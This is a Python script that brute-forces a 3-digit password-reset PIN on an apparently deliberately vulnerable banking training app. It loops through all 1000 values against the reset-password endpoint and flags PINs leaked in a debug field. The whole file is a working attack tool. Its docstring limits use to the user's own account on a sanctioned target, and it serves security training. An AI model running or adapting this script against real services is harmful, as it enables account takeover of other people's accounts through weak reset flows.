#!/usr/bin/env python3
"""
pin_bruteforce.py — brute-force the 3-digit password-reset PIN on vuln-bank.

The reset PIN is only 3 digits (000-999 = 1000 values) and the endpoint applies
no rate limiting or attempt lockout, so the whole keyspace is trivially searchable.

Ethical design: point this at YOUR OWN account on a sanctioned target. It resets
*your* password. It stops the instant it succeeds (so it rarely sends all 1000),
and a small delay keeps a shared host from being hammered.

Flow:
  1. (optional) request a fresh reset PIN via /api/<ver>/forgot-password
  2. try reset_pin = 000..999 against /api/<ver>/reset-password with a new password
  3. stop on the first success

Usage:
    python3 pin_bruteforce.py --base https://vulnbank.org --username sj_test_xxxx \\
        --new-password 'NewPw_123!' --trigger
"""
import argparse
import json
import sys
import time
import urllib.request
import urllib.error

UA = "OffSec-Portfolio-Recon/1.0 (educational; vuln-bank training)"


def post(base, path, payload, timeout):
    data = json.dumps(payload).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data, method="POST",
                                 headers={"Content-Type": "application/json", "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--base", required=True)
    ap.add_argument("--username", required=True, help="YOUR OWN account")
    ap.add_argument("--new-password", required=True)
    ap.add_argument("--ver", default="v2", choices=["v1", "v2", "v3"])
    ap.add_argument("--trigger", action="store_true", help="request a fresh PIN first")
    ap.add_argument("--delay", type=float, default=0.05, help="seconds between attempts")
    ap.add_argument("--timeout", type=float, default=20.0)
    args = ap.parse_args()
    u = args.username

    if args.trigger:
        st, body = post(args.base, f"/api/{args.ver}/forgot-password", {"username": u}, args.timeout)
        print(f"[trigger] HTTP {st} | {body.get('message','')}")
        # v1 leaks the PIN in debug_info — note it if present (no brute-force needed)
        leaked = (body.get("debug_info") or {}).get("pin")
        if leaked:
            print(f"[trigger] *** PIN LEAKED in response: {leaked} (brute-force unnecessary) ***")

    print(f"[brute] trying 000-999 on /api/{args.ver}/reset-password ...")
    start = time.time()
    for n in range(1000):
        pin = f"{n:03d}"
        st, body = post(args.base, f"/api/{args.ver}/reset-password",
                        {"username": u, "reset_pin": pin, "new_password": args.new_password},
                        args.timeout)
        if body.get("status") == "success" or (st == 200 and "success" in str(body.get("message", "")).lower()):
            dt = time.time() - start
            print(f"[brute] SUCCESS at PIN {pin} after {n+1} attempts ({dt:.1f}s) | {body.get('message','')}")
            return 0
        if n % 100 == 0 and n:
            print(f"[brute] ...{n} tried")
        time.sleep(args.delay)
    print("[brute] exhausted 000-999 without success (PIN may have rotated/expired)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
